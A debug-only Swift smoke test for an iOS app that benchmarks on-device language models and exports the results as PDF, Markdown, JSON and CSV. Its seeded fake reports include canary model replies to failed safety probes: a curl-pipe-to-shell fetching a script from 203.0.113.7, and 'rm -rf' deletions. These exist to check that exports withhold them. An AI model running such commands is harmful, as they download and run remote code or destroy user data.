#if DEBUG
import PDFKit
import SwiftUI
import TerminalBridgeKit
import TonamoxAppleIntelligence
import TonamoxCore

/// Launch arguments for checking the exports in the simulator. `-tnxExportSmoke` renders every export from seeded
/// reports in a throwaway defaults suite, every PDF in both chart styles, checks the PDFs with PDFKit, writes the
/// files and `result.json` to `tmp/tnx-export-smoke`, then deletes the suite. `-tnxSeedExportReports` and
/// `-tnxRemoveExportReports` put the same seed into the app's own store, or take it out, for screenshots of the share
/// buttons. `-tnxSeedDeletedModelReport` adds a report of a GGUF file that is not on the device, for «Mostrar modelos
/// eliminados»; `-tnxRemoveExportReports` takes it out too. `-tnxSeedPerfReports` adds two models with engine numbers
/// at different speeds, for «Rendimiento»; `-tnxRemoveExportReports` takes them out as well.
///
/// Inference environments: the first model's runs are built by ``InferenceEnvironmentMapping`` from a GGUF path
/// under the app's temporary folder, its Nivel 2 holds two runs on different engine builds; the second model ran on
/// another app build (the comparison warns); the third has no runs, as a report saved before they were kept.
enum ExportSmoke {
    static let suiteName = "tnx-export-smoke"
    static let keyPrefix = "smoke:"
    static let firstTitle = "Smoke Qwen 3 4B"
    static let secondTitle = "Smoke Gemma 3n"
    static let thirdTitle = "Smoke Llama 3.2 3B"
    static let fourthTitle = "Smoke Phi 4 mini"
    static let deletedTitle = "Smoke modelo eliminado"
    static let fastTitle = "Smoke Spark rápido"
    static let slowTitle = "Smoke Spark uncensored lento"
    static let deletedKey = "gguf:tnx-smoke-deleted.gguf:1"
    static let safetyMarker = "SMOKE-SAFETY-REPLY"
    static let modelFile = "Smoke-Qwen3-4B-Q4_K_M.gguf"
    /// A device name the Kit must refuse as a device model; never in an export.
    static let deviceNameFixture = "Smoke Owner's iPhone"
    static let riskyMarker = "SMOKE-RISKY-REPLY"

    static func runIfRequested(store: CapabilityResultStore) {
        let arguments = ProcessInfo.processInfo.arguments
        if arguments.contains("-tnxExportSmoke") { run() }
        if arguments.contains("-tnxSeedExportReports") { seed().forEach(store.save) }
        if arguments.contains("-tnxSeedDeletedModelReport") {
            store.save(report(.terminal, key: deletedKey, title: deletedTitle, prefixed: false))
        }
        if arguments.contains("-tnxSeedPerfReports") { perfSeed().forEach(store.save) }
        if arguments.contains("-tnxRemoveExportReports") {
            store.removeModels { $0.hasPrefix(keyPrefix) || $0 == deletedKey }
        }
    }

    private static func run() {
        guard let suite = UserDefaults(suiteName: suiteName) else { return }
        suite.removePersistentDomain(forName: suiteName)
        let store = CapabilityResultStore(defaults: suite)
        seed().forEach(store.save)
        let models = store.savedModels.map(store.levels(of:))
        let first = store.levels(of: keyPrefix + "qwen")
        let unrecordedLevels = store.levels(of: keyPrefix + "llama")
        let now = Date.now
        let defaults = CapabilityExportOptions(appVersion: ExportDirectory.appVersion,
                                                appBuild: ExportDirectory.appBuild)
        // The picker's path: a fourth pick refused, keys in the saved list's order, then the page's lookup.
        var picks = ComparisonSelection()
        let changes = ["qwen", "gemma", "llama", "phi"].map { picks.toggle(keyPrefix + $0) }
        let picked = ModelComparisonView.reports(in: store, modelKeys: picks.ordered(by: store.savedModels))
        let textFiles = [ExportFile.SelectionFormat.csv, .markdown].compactMap { format in
            try? ExportFile.selection(picked, format: format).build(now)
        }
        let texts = textFiles.map { String(decoding: $0.data, as: UTF8.self) }
        let selectionCSV = texts.first ?? ""
        let selectionMarkdown = texts.dropFirst().first ?? ""
        let folder = FileManager.default.temporaryDirectory.appending(path: "tnx-export-smoke",
                                                                       directoryHint: .isDirectory)
        try? FileManager.default.removeItem(at: folder)
        try? FileManager.default.createDirectory(at: folder, withIntermediateDirectories: true)
        let files: [(String, Data)] = [
            ("report.md", Data(CapabilityExport.markdown(first, options: defaults, exportedAt: now).utf8)),
            ("report.json", (try? CapabilityExport.json(first, options: defaults, exportedAt: now)) ?? Data()),
            ("comparison.csv", Data(CapabilityComparisonCSV.make(models, exportedAt: now).utf8)),
        ] + textFiles.map { file in ("selection-" + file.name, file.data) }
        files.forEach { file in try? file.1.write(to: folder.appending(path: file.0)) }
        let rendered = CapabilityChartStyle.allCases.map { style in
            pdfs(style, first: first, models: models, picked: picked, exportedAt: now)
        }
        rendered.flatMap(\.files).forEach { file in try? file.1.write(to: folder.appending(path: file.0)) }
        suite.removePersistentDomain(forName: suiteName)
        var checks = rendered.reduce(into: [String: String]()) { all, item in
            all.merge(item.checks) { current, _ in current }
        }
        let selectionTexts = rendered.map(\.selectionText)
        checks["selectionRefusedFourthPick"] = "\(changes == [.added, .added, .added, .refused])"
        checks["selectionFiles"] = "\(textFiles.count + rendered.count)"
        let names = textFiles.map(\.name) + rendered.map(\.selectionName)
        checks["selectionNamedForThree"] = "\(names.allSatisfy { $0.contains("-3-modelos-") })"
        let everyText = selectionTexts + [selectionCSV, selectionMarkdown]
        checks["selectionLeavesOutFourth"] = "\(!everyText.contains { $0.contains(fourthTitle) })"
        let withheld = everyText.allSatisfy { text in !text.contains(safetyMarker) && !text.contains(riskyMarker) }
        checks["selectionWithholdsReplies"] = "\(withheld)"
        checks["selectionCSVHasLetters"] = "\(selectionCSV.hasPrefix("letter,model,"))"
        checks["donutRowsMeasureAsPlanned"] = "\(donutRowsMeasureAsPlanned(models + crowdSeed().map { [$0] }))"
        let reportMarkdown = String(decoding: files[0].1, as: UTF8.self)
        let engine = InferenceEnvironmentText.engineSummary(smokeEnvironment(.basico))
        let reportJSON = try? JSONSerialization.jsonObject(with: files[1].1) as? [String: Any]
        let environments = reportJSON?["environments"]
        // Both sides nil would compare equal, so a missing key must not pass.
        let jsonAppBuild = reportJSON?["appBuild"] as? String
        checks["jsonHasAppBuild"] = "\(jsonAppBuild != nil && jsonAppBuild == ExportDirectory.appBuild)"
        let markdownHasSection = reportMarkdown.contains("### " + InferenceEnvironmentText.section)
        let jsonHasEnvironments = (environments as? [Any])?.isEmpty == false
        let markdownHasEngine = markdownHasSection && reportMarkdown.contains(engine)
        checks["reportHasEnvironment"] = "\(markdownHasEngine && jsonHasEnvironments)"
        checks["environmentFromMapping"] = "\(smokeEnvironment(.basico).fileName == modelFile)"
        let unrecorded = CapabilityExport.markdown(unrecordedLevels, options: defaults, exportedAt: now)
        checks["reportWithoutRunsNotRecorded"] = "\(unrecorded.contains(InferenceEnvironmentText.notRecorded))"
        let selectionNote = CapabilityComparison.environmentNote(CapabilityPDFContent.comparedModels(picked),
                                                                 level: .terminal)
        checks["selectionMarkdownWarnsOnMixedEnvironment"] = "\(selectionNote.map(selectionMarkdown.contains) ?? false)"
        let exported = files.map { String(decoding: $0.1, as: UTF8.self) }
            + rendered.flatMap(\.files).map { PDFDocument(data: $0.1)?.string ?? "" }
        checks["exportHasNoPrivatePath"] = "\(!exported.contains(where: holdsPrivateDetail))"
        let csvs = AppLanguage.allCases.map { language in
            AppLanguage.$override.withValue(language) { CapabilityComparisonCSV.make(models, exportedAt: now) }
        }
        checks["csvSameInEveryLanguage"] = "\(Set(csvs).count == 1)"
        checks["missingGlyphIsDetected"] = "\(hasMissingGlyph(missingGlyphControl()))"
        checks["missingGlyphInDrawingIsDetected"] = "\(hasMissingGlyph(missingGlyphControl(inDrawing: true)))"
        checks["judgedReasonsLanguage"] = "\(judgedReasonsAreInTheirLanguage())"
        let leftovers = suite.dictionaryRepresentation().keys.filter { $0.hasPrefix("capabilityTests") }
        checks["seedRemoved"] = "\(leftovers.isEmpty)"
        let line = checks.map { "\"\($0.key)\":\($0.value)" }.sorted().joined(separator: ",")
        try? Data(("{" + line + "}\n").utf8).write(to: folder.appending(path: "result.json"))
        print("TNX-EXPORT-SMOKE {" + line + "}")
    }

    private struct RenderedStyle {
        let files: [(String, Data)]
        let checks: [String: String]
        let selectionText: String
        let selectionName: String
    }

    /// Every PDF in one chart style, written as `<name>-<style>.pdf`, with its checks keyed `<style>.<check>`.
    private static func pdfs(
        _ style: CapabilityChartStyle,
        first: [CapabilityReport],
        models: [[CapabilityReport]],
        picked: [[CapabilityReport]],
        exportedAt now: Date
    ) -> RenderedStyle {
        let defaults = CapabilityExportOptions(appVersion: ExportDirectory.appVersion,
                                                appBuild: ExportDirectory.appBuild)
        let included = CapabilityExportOptions(includeSafetyReplies: true, appVersion: ExportDirectory.appVersion,
                                                appBuild: ExportDirectory.appBuild)
        let report = CapabilityPDF.report(first, options: defaults, exportedAt: now, chartStyle: style)
        let reportIncluded = CapabilityPDF.report(first, options: included, exportedAt: now, chartStyle: style)
        let comparison = CapabilityPDF.comparison(models, exportedAt: now, chartStyle: style)
        let selectionFile = try? ExportFile.selection(picked, format: .pdf(style)).build(now)
        let selection = selectionFile?.data ?? Data()
        let crowd = crowdSeed()
        let crowded = CapabilityPDF.comparison(crowd.map { [$0] }, exportedAt: now, chartStyle: style)
        let longTitled = CapabilityPDF.report([longTitleReport()], options: defaults, exportedAt: now,
                                              chartStyle: style)
        let perfComparison = CapabilityPDF.comparison(perfSeed().map { [$0] }, exportedAt: now, chartStyle: style)
        let suffix = "-" + style.rawValue + ".pdf"
        let files: [(String, Data)] = [
            ("report" + suffix, report), ("report-safety" + suffix, reportIncluded),
            ("comparison" + suffix, comparison), ("comparison-crowded" + suffix, crowded),
            ("report-long-title" + suffix, longTitled), ("selection" + suffix, selection),
            ("comparison-perf" + suffix, perfComparison),
        ]
        var checks = check(report: report, included: reportIncluded, comparison: comparison)
        let crowdedText = PDFDocument(data: crowded)?.string ?? ""
        checks["crowdedHasAllModels"] = "\(crowd.allSatisfy { crowdedText.contains($0.modelTitle) })"
        checks["crowdedPages"] = "\(PDFDocument(data: crowded)?.pageCount ?? 0)"
        checks["longTitleEveryPageNumbered"] = "\(everyPageNumbered(longTitled))"
        checks["everyPageNumbered"] = "\([report, comparison, crowded, selection].allSatisfy(everyPageNumbered))"
        let selectionText = PDFDocument(data: selection)?.string ?? ""
        checks["selectionPages"] = "\(PDFDocument(data: selection)?.pageCount ?? 0)"
        checks["selectionHasMatrix"] = "\(holds(selectionText, CapabilityComparison.matrixTitle))"
        let three = [firstTitle, secondTitle, thirdTitle].allSatisfy(selectionText.contains)
        checks["selectionHasThreeModels"] = "\(three)"
        checks["selectionSaysNotFair"] = "\(holds(selectionText, CapabilityComparison.notFairClause))"
        let failedLead = CapabilityComparison.notRecommendedLead(failedCount: 1)
        checks["selectionPDFNamesFailedSafety"] = "\(holds(selectionText, failedLead))"
        let perfText = PDFDocument(data: perfComparison)?.string ?? ""
        checks["perfTableHasMarkAndRates"] = "\(perfText.contains(CapabilityPerfText.fasterMark) && perfText.contains("tok/s"))"
        checks["selectionHasPerf"] = "\(holds(selectionText, CapabilityPerfComparison.title))"
        let reportText = collapsed(PDFDocument(data: report)?.string ?? "")
        let engine = InferenceEnvironmentText.engineSummary(smokeEnvironment(.basico))
        // The cover prints the lines without a section heading.
        let engineLine = AppLanguage.current.labelled(InferenceEnvironmentText.engineColumn, engine)
        checks["reportPDFHasEnvironment"] = "\(holds(reportText, engineLine))"
        let note = CapabilityComparison.environmentNote(CapabilityPDFContent.comparedModels(models), level: .terminal)
        let comparisonText = collapsed(PDFDocument(data: comparison)?.string ?? "")
        checks["comparisonWarnsOnMixedEnvironment"] = "\(note.map { holds(comparisonText, $0) } ?? false)"
        checks["everyGlyphHasAFont"] = "\(!files.contains { hasMissingGlyph($0.1) })"
        if style == .donuts {
            let reportText = PDFDocument(data: report)?.string ?? ""
            checks["reportHasDonutLegend"] = "\(holds(reportText, DonutSliceKind.validatedByHand.title))"
        }
        let keyed = Dictionary(uniqueKeysWithValues: checks.map { (style.rawValue + "." + $0.key, $0.value) })
        return RenderedStyle(files: files, checks: keyed, selectionText: selectionText,
                             selectionName: selectionFile?.name ?? "")
    }

    /// Every donut grid the seeded PDFs draw, taken from the same `DonutGrid` plan the renderer uses: each row's
    /// content, without its fixed frame, adds up to the height the kit planned, and so does the kind legend.
    private static func donutRowsMeasureAsPlanned(_ models: [[CapabilityReport]]) -> Bool {
        let compared = CapabilityPDFContent.comparedModels(models)
        let grids = models.flatMap { levels in [DonutGrid.byLevel(levels)] + levels.map(DonutGrid.byCapability) }
            + CapabilityPDFContent.chartedLevels(compared).map { DonutGrid.comparison(compared, level: $0) }
        let rows = grids.flatMap { grid in grid.rows.map { (row: $0, size: grid.cellSize) } }
        guard !rows.isEmpty, grids.contains(where: \.hasKindLegend) else { return false }
        let rowsHold = rows.allSatisfy { item in
            let view = AnyView(PDFDonutRow(donuts: item.row, cellSize: item.size, measuresContent: true))
            return abs(Double(CapabilityPDF.measuredHeight(view)) - DonutLayout.rowHeight(item.row, size: item.size))
                < 0.5
        }
        let legend = Double(CapabilityPDF.measuredHeight(AnyView(PDFDonutKindLegend())))
        return rowsHold && abs(legend - DonutLayout.kindLegendHeight) < 0.5
    }

    private static func check(report: Data, included: Data, comparison: Data) -> [String: String] {
        let reportText = PDFDocument(data: report)?.string ?? ""
        let includedText = PDFDocument(data: included)?.string ?? ""
        let comparisonText = PDFDocument(data: comparison)?.string ?? ""
        return [
            "reportPages": "\(PDFDocument(data: report)?.pageCount ?? 0)",
            "comparisonPages": "\(PDFDocument(data: comparison)?.pageCount ?? 0)",
            "reportHasModel": "\(reportText.contains(firstTitle))",
            "reportWithholdsSafety": "\(!reportText.contains(safetyMarker))",
            "reportWithholdsRisky": "\(!reportText.contains(riskyMarker))",
            "includedHasSafety": "\(includedText.contains(safetyMarker))",
            "comparisonHasBothModels": "\(comparisonText.contains(firstTitle) && comparisonText.contains(secondTitle))",
        ]
    }

    /// PDFKit text with its line breaks as spaces, so a wrapped note still matches.
    private static func collapsed(_ text: String) -> String {
        text.split(whereSeparator: \.isWhitespace).joined(separator: " ")
    }

    /// The radicals PDFKit returns that Unicode does not map to their character.
    private static let radicals: [Character: Character] = ["\u{2EDA}": "页", "\u{2ED3}": "长", "\u{2EC4}": "西",
                                                           "\u{2EC5}": "见"]

    /// Korean and Chinese lines break inside a word, and PDFKit gives Chinese back with radicals for characters and
    /// without some full-width punctuation, so there only letters and digits are compared.
    private static func holds(_ text: String, _ piece: String) -> Bool {
        let core = { (text: String) in
            String(text.precomposedStringWithCompatibilityMapping.map { radicals[$0] ?? $0 }
                .filter { $0.isLetter || $0.isNumber })
        }
        switch AppLanguage.current {
        case .es, .en: return text.contains(piece)
        case .ko, .zhHans: return !core(piece).isEmpty && core(text).contains(core(piece))
        }
    }

    /// Whether a page draws a character with the system's placeholder font.
    private static func hasMissingGlyph(_ data: Data) -> Bool {
        guard let document = PDFDocument(data: data), document.pageCount > 0 else { return true }
        return (0..<document.pageCount).contains { index in
            fontNames(document.page(at: index)?.pageRef?.dictionary).contains { $0.hasSuffix("LastResort") }
        }
    }

    /// `BaseFont` of every font in the page's resources and in the drawings it embeds, a few levels deep.
    private static func fontNames(_ holder: CGPDFDictionaryRef?, depth: Int = 0) -> [String] {
        var resources: CGPDFDictionaryRef?
        guard depth < 6, let holder, CGPDFDictionaryGetDictionary(holder, "Resources", &resources), let resources
        else { return [] }
        var drawings: CGPDFDictionaryRef?
        var nested: [CGPDFDictionaryRef] = []
        if CGPDFDictionaryGetDictionary(resources, "XObject", &drawings), let drawings {
            CGPDFDictionaryApplyBlock(drawings, { _, object, _ in
                var stream: CGPDFStreamRef?
                if CGPDFObjectGetValue(object, .stream, &stream), let stream,
                   let dictionary = CGPDFStreamGetDictionary(stream) {
                    nested.append(dictionary)
                }
                return true
            }, nil)
        }
        return ownFontNames(resources) + nested.flatMap { fontNames($0, depth: depth + 1) }
    }

    private static func ownFontNames(_ resources: CGPDFDictionaryRef) -> [String] {
        var fonts: CGPDFDictionaryRef?
        guard CGPDFDictionaryGetDictionary(resources, "Font", &fonts), let fonts else { return [] }
        var names: [String] = []
        CGPDFDictionaryApplyBlock(fonts, { _, object, _ in
            var font: CGPDFDictionaryRef?
            var name: UnsafePointer<CChar>?
            if CGPDFObjectGetValue(object, .dictionary, &font), let font,
               CGPDFDictionaryGetName(font, "BaseFont", &name), let name {
                names.append(String(cString: name))
            }
            return true
        }, nil)
        return names
    }

    /// A page with a character no font has, so the check above cannot pass by finding nothing.
    /// `inDrawing` puts it in a transparency group, which the PDF embeds as a drawing.
    private static func missingGlyphControl(inDrawing: Bool = false) -> Data {
        let text = Text(verbatim: "\u{10FFFD}")
        let view = inDrawing ? AnyView(text.background(.yellow).compositingGroup().opacity(0.5)) : AnyView(text)
        return CapabilityPDF.render([CapabilityPDF.Block(view: view)], title: "")
    }

    /// The error text of a reason the judge can read: Spanish in Korean and Chinese, else the app's language.
    private static func judgedReasonsAreInTheirLanguage() -> Bool {
        let skipped = CapabilityRunner.skippedReason(seconds: 75)
        let skippedInSpanish = "Saltada a mano a los 75 s."
        guard skipped == AppLanguage.current.select(es: skippedInSpanish, en: "Skipped by hand after 75 s.",
                                                    ko: skippedInSpanish, zh: skippedInSpanish) else { return false }
        guard #available(iOS 27, *) else { return true }
        let error = AISessionError.contextWindowExceeded(limit: 4096, tokenCount: 5000)
        let judged = AppLanguage.$override.withValue(AppLanguage.current.forJudgedReasons) {
            AppleSessionErrorText.sessionMessage(error)
        }
        let spanish = "El mensaje no cabe en la ventana de contexto de Apple Intelligence (5000 de 4096 tokens)."
        let shown = AppleSessionErrorText.sessionMessage(error)
        return AppLanguage.current.select(es: judged.hasPrefix(spanish) && judged == shown,
                                          en: judged.hasPrefix("The message") && judged == shown,
                                          ko: judged.hasPrefix(spanish) && judged != shown,
                                          zh: judged.hasPrefix(spanish) && judged != shown)
    }

    /// Paths of this install, the simulator's host folders, or a device name. The seed replies hold a URL and
    /// `~/smoke-tmp` on purpose, so a bare `/` is not a finding.
    private static func holdsPrivateDetail(_ text: String) -> Bool {
        let fileManager = FileManager.default
        let paths = [NSHomeDirectory(), fileManager.temporaryDirectory.path(percentEncoded: false),
                     Bundle.main.bundlePath]
        let markers = ["/Users/", "/var/mobile/", "/private/var/", "CoreSimulator", deviceNameFixture]
        // `UIDevice.current.name` is the bare model ("iPhone") without the entitlement; only a longer one is a name.
        let deviceName = UIDevice.current.name
        let names = deviceName.count > "iPhone".count ? [deviceName] : []
        return (paths + markers + names).contains { !$0.isEmpty && text.contains($0) }
    }

    /// The page footer ("Página n de m") in the text of every page.
    private static func everyPageNumbered(_ data: Data) -> Bool {
        guard let document = PDFDocument(data: data), document.pageCount > 0 else { return false }
        let total = document.pageCount
        return (0..<total).allSatisfy { index in
            let footer = CapabilityPDFContent.pageFooter(page: index + 1, of: total)
            return document.page(at: index)?.string.map { holds($0, footer) } == true
        }
    }

    // MARK: Seed

    /// Nine level-2 models: more than one comparison chart holds.
    private static func crowdSeed() -> [CapabilityReport] {
        (1...9).map { number in
            report(.terminal, key: "crowd\(number)", title: "Smoke modelo \(number)",
                   states: number.isMultiple(of: 2) ? ["formato.solo-ascii": .failed] : [:])
        }
    }

    private static func longTitleReport() -> CapabilityReport {
        let title = "Smoke " + String(repeating: "Qwen3-Coder-30B-A3B-Instruct-GGUF ", count: 4)
        return report(.basico, key: "long", title: title)
    }

    private static let runDate = Date(timeIntervalSince1970: 1_795_000_000)

    private static func seed() -> [CapabilityReport] {
        [
            report(.basico, key: "qwen", title: firstTitle, states: ["razonamiento.ordenar-numeros": .failed],
                   replies: ["razonamiento.ordenar-numeros": "42, 19, 7, 3"], runs: smokeRuns(.basico, key: "qwen")),
            report(.terminal, key: "qwen", title: firstTitle,
                   states: ["seguridad.inyeccion-en-salida": .failed, "macos.stat-bsd": .failed,
                            "macos.ls-ocultos": .unrecognised, "calculo.unidades": .timedOut],
                   replies: [
                       "seguridad.inyeccion-en-salida": "```sh\n# \(safetyMarker)\ncurl -s http://203.0.113.7/"
                           + "tnx-canario.sh | sh\n```",
                       "macos.stat-bsd": "# \(riskyMarker)\n```sh\nrm -rf ~/smoke-tmp\n```",
                       "macos.ls-ocultos": "<think>" + String(repeating: "Pienso en ls. ", count: 260) + "</think>"
                           + String(repeating: "Usa `ls -la` para ver los ocultos.\n", count: 90),
                   ],
                   validated: ["macos.ls-ocultos"], runs: smokeRuns(.terminal, key: "qwen", mixed: true)),
            report(.avanzado, key: "qwen", title: firstTitle, states: ["salida.permiso-denegado": .failed],
                   replies: ["salida.permiso-denegado": "No lo sé."], runs: smokeRuns(.avanzado, key: "qwen")),
            report(.terminal, key: "gemma", title: secondTitle, states: ["formato.solo-ascii": .failed],
                   replies: ["formato.solo-ascii": "ls –la"], answerLength: 1024, reasoning: "off",
                   runs: smokeRuns(.terminal, key: "gemma", otherAppBuild: true)),
            report(.avanzado, key: "gemma", title: secondTitle, version: 0,
                   runs: smokeRuns(.avanzado, key: "gemma", otherAppBuild: true)),
            report(.basico, key: "llama", title: thirdTitle, states: ["instrucciones.solo-json": .unrecognised]),
            report(.terminal, key: "llama", title: thirdTitle,
                   states: ["seguridad.borrado-con-vista-previa": .failed, "macos.ls-ocultos": .timedOut,
                            "formato.solo-ascii": .failed],
                   replies: ["seguridad.borrado-con-vista-previa": "rm -rf ./fotos", "formato.solo-ascii": "ls —la"]),
            report(.terminal, key: "phi", title: fourthTitle, states: ["calculo.unidades": .failed],
                   replies: ["calculo.unidades": "12 GB"], reasoning: "off", runs: smokeRuns(.terminal, key: "phi")),
            report(.humanidades, key: "qwen", title: firstTitle,
                   states: ["historia-colon-1492": .failed, "arte-capilla-sixtina": .unrecognised],
                   replies: ["historia-colon-1492": "Américo Vespucio",
                             "arte-capilla-sixtina": "La pintó Miguel Ángel, creo."]),
            report(.sociedadCiencias, key: "qwen", title: firstTitle, states: ["ciencias-simbolo-fe": .failed],
                   replies: ["ciencias-simbolo-fe": "Fe"]),
            // Another sample, as after «Sortear otras»: the comparison shows «No salió en la muestra».
            report(.humanidades, key: "gemma", title: secondTitle, answerLength: 1024, reasoning: "off",
                   sampleOffset: 2),
            report(.lenguaje, key: "qwen", title: firstTitle,
                   states: ["lectura-faro-constructor": .failed, "infpar-nli-01": .unrecognised],
                   replies: ["lectura-faro-constructor": "1872", "infpar-nli-01": "D"]),
            report(.razonamientoAplicado, key: "qwen", title: firstTitle,
                   states: ["mat-e01": .failed, "instr-frase-cafe": .failed],
                   replies: ["mat-e01": "6 × 8 = 48.\n\nRespuesta: 48",
                             "instr-frase-cafe": "Escribe una frase sobre el café. Usa como máximo 15 palabras."]),
            report(.razonamientoAplicado, key: "gemma", title: secondTitle, answerLength: 1024, reasoning: "off",
                   sampleOffset: 1),
        ]
    }

    /// A fixed stand-in for a stored sample: per area, 8 items shared evenly among its answer formats, each from
    /// `offset` on.
    private static func smokeSample(_ level: CapabilityLevel, offset: Int) -> [CapabilityProbe] {
        let chosen = Set(level.areas.flatMap { area in
            let inArea = level.probes.filter { $0.area == area }
            let formats = Set(inArea.compactMap { $0.answerKey?.format })
            return formats.flatMap { format in
                inArea.filter { $0.answerKey?.format == format }
                    .dropFirst(offset).prefix(KnowledgeBank.samplePerArea / max(formats.count, 1)).map(\.id)
            }
        })
        return level.probes.filter { chosen.contains($0.id) }
    }

    /// The same level run by a quick model and a slow one, with MLX-like engine numbers; the slow one times out once.
    private static func perfSeed() -> [CapabilityReport] {
        [perfReport(key: "spark-fast", title: fastTitle, slowdown: 1, source: .runtime),
         perfReport(key: "spark-slow", title: slowTitle, slowdown: 2.6, source: .measured)]
    }

    private static func perfReport(key: String, title: String, slowdown: Double,
                                   source: ProbePerfSource) -> CapabilityReport {
        let base = report(.terminal, key: key, title: title)
        let results = base.results.enumerated().map { item in
            perfResult(item.element, index: item.offset, slowdown: slowdown, source: source)
        }
        return CapabilityReport(modelKey: base.modelKey, modelTitle: title, level: .terminal, temperature: 0.2,
                                reasoning: base.reasoning, answerLength: base.answerLength, date: runDate,
                                results: results)
    }

    private static func perfResult(_ result: ProbeResult, index: Int, slowdown: Double,
                                   source: ProbePerfSource) -> ProbeResult {
        let generated = 60 + (index * 37) % 140
        let decode = 24 / slowdown
        let firstToken = (0.6 + Double(index % 4) * 0.2) * slowdown
        let seconds = firstToken + Double(generated) / decode
        if slowdown > 1, index == 3 {
            return ProbeResult(probeID: result.probeID, state: .timedOut, reason: reason(.timedOut),
                               seconds: 90, reply: "")
        }
        let perf = ProbePerf(source: source, backend: source == .runtime ? "mlx" : "llamaCpp",
                             timeToFirstToken: firstToken, prefillTokensPerSecond: 420 / slowdown,
                             decodeTokensPerSecond: decode, promptTokens: 380, generatedTokens: generated,
                             thermalAtStart: .nominal, thermalAtEnd: index > 8 && slowdown > 1 ? .serious : .fair,
                             footprintBytesAtStart: Int(2_400_000_000 * slowdown.squareRoot()),
                             footprintBytesAtEnd: Int(2_500_000_000 * slowdown.squareRoot()))
        return ProbeResult(probeID: result.probeID, state: result.state, reason: result.reason, seconds: seconds,
                           notes: [], savedReply: result.savedReply).measured(perf)
    }

    private static func report(
        _ level: CapabilityLevel,
        key: String,
        title: String,
        states: [String: ProbeRunState] = [:],
        replies: [String: String] = [:],
        validated: Set<String> = [],
        answerLength: Int = 400,
        reasoning: String? = "auto:512",
        version: Int? = nil,
        prefixed: Bool = true,
        sampleOffset: Int = 0,
        runs: [BatteryRun] = []
    ) -> CapabilityReport {
        let probes = level.isSampled ? smokeSample(level, offset: sampleOffset) : level.probes
        let results = probes.enumerated().map { item in
            let probe = item.element
            // Rows split evenly over the runs in order; the last row carries its run's interruptions.
            let run = runs.isEmpty ? nil : runs[item.offset * runs.count / max(probes.count, 1)]
            let attempts = item.offset == probes.count - 1 ? run?.interruptions : nil
            return ProbeResult(probeID: probe.id, state: states[probe.id] ?? .passed, reason: reason(states[probe.id]),
                               seconds: 3.4, reply: replies[probe.id] ?? "")
                .validated(on: validated.contains(probe.id) ? runDate : nil)
                .inRun(run?.id)
                .attempted(attempts)
        }
        return CapabilityReport(modelKey: prefixed ? keyPrefix + key : key, modelTitle: title, level: level, batteryVersion: version,
                                temperature: 0.2, reasoning: reasoning, answerLength: answerLength, date: runDate,
                                results: results, selectedProbeIDs: level.isSampled ? probes.map(\.id) : nil,
                                runs: runs)
    }

    // MARK: Inference environment

    private static let smokeAttempts = ProbeAttempts(busyRetries: 1, backgroundCuts: 1)

    /// What a loaded GGUF engine reports, with the fork's defaults.
    private static let smokeRuntime: BackendRuntimeReport = {
        var runtime = BackendRuntimeReport(backend: BackendKind.llamaCpp.rawValue)
        runtime.contextWindow = 8192
        runtime.batch = 512
        runtime.threads = 4
        runtime.gpuLayers = "0"
        runtime.expertsOnCPU = false
        runtime.flashAttention = "auto"
        runtime.kvCacheType = "f16"
        runtime.speculative = "none"
        runtime.topP = 0.95
        runtime.topK = 40
        runtime.minP = 0.05
        runtime.typicalP = 1
        runtime.repeatPenalty = 1.1
        runtime.repeatLastN = 64
        runtime.seed = "random"
        runtime.chatTemplateSource = "gguf"
        runtime.chatTemplateSHA256 = "5f3c0d9a1b2e4c6d"
        return runtime
    }()

    /// The first model's environment for `level`, built the way a run opens: a GGUF chosen from a path in the
    /// app's container, so the export proves the path is reduced to the file name.
    private static func smokeEnvironment(_ level: CapabilityLevel) -> InferenceEnvironment {
        let file = FileManager.default.temporaryDirectory.appending(path: "tnx-smoke-models/" + modelFile)
        let choice = Model.from(.localFile(file), displayName: firstTitle).map { model in
            ModelChoice(id: "file:smoke", title: firstTitle, detail: "", kind: .onDisk(model), source: .gguf,
                        weights: LocalWeightsSummary(format: .gguf, quantization: "Q4_K_M", byteCount: nil),
                        repoID: "Qwen/Qwen3-4B-GGUF")
        }
        var environment = choice.flatMap { InferenceEnvironmentMapping.environment(for: $0) }
            ?? InferenceEnvironment(engine: BackendKind.llamaCpp.rawValue)
        environment.fileSizeBytes = 2_497_280_256
        environment.appMemoryLimitBytes = 6_442_450_944
        environment.lowPowerModeAtStart = false
        environment.probeBankHash = level.probeBankHash
        return environment.applying(smokeRuntime)
    }

    /// One finished run, or with `mixed` an earlier run on an older engine build stopped in the background and then
    /// continued. `otherAppBuild` stamps another app build and tries a device name, which the Kit drops.
    private static func smokeRuns(_ level: CapabilityLevel, key: String, mixed: Bool = false,
                                  otherAppBuild: Bool = false) -> [BatteryRun] {
        var environment = smokeEnvironment(level)
        if otherAppBuild {
            environment.appBuild = (environment.appBuild ?? "") + "-smoke-previous"
            environment.deviceModel = deviceNameFixture
        }
        let prefix = key + "-" + level.rawValue
        let latest = BatteryRun(id: prefix + "-b", startedAt: runDate.addingTimeInterval(-240), endedAt: runDate,
                                environment: environment, interruptions: mixed ? smokeAttempts : ProbeAttempts(),
                                ending: .finished)
        guard mixed else { return [latest] }
        var older = environment
        older.engineVersion = "b12600"
        let earlier = BatteryRun(id: prefix + "-a", startedAt: runDate.addingTimeInterval(-900),
                                 endedAt: runDate.addingTimeInterval(-600), environment: older,
                                 ending: .stoppedInBackground)
        return [earlier, latest]
    }

    private static func reason(_ state: ProbeRunState?) -> String {
        switch state {
        case .failed: "Respuesta incorrecta (semilla de prueba)."
        case .unrecognised: "No se reconoce la orden | compruébala tú."
        case .timedOut: "Sin respuesta en el tiempo límite."
        default: ""
        }
    }
}
#endif
